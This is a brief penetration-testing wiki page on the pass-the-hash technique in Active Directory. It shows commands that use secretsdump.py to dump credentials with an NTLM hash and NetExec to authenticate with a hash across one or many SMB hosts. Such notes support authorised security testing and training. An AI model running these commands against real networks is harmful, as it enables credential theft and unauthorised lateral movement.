---
title : "Pass-the-hash"
# pre : ' '
description : "Use the hash of a user to authenticate around the network."
date : 2020-07-08T09:50:00+02:00
lastReviewed: 2026-12-25
# hidden : true
# draft : true
weight : 60
tags : ["Techniques", "Active Directory"]
---

---

Use the hash of a user to authenticate around the network.

## Secretsdump.py

```plain
secretsdump.py offsec/Taskscheduler@10.10.10.10 -hashes :8db8440e2ae574cc606de9d7be466820
```

## NetExec

[NetExec]({{< ref "../../framework/netexec" >}}) replaces CrackMapExec, which is no longer maintained. The options below are the same in both.

```bash
nxc smb 10.10.10.10 -u johndo -H 8db8440e2ae574cc606de9d7be466820
nxc smb ip-list.txt -u johndo -H 8db8440e2ae574cc606de9d7be466820
```

[En.hackndo.com - Pass-The-Hash](https://en.hackndo.com/pass-the-hash/)
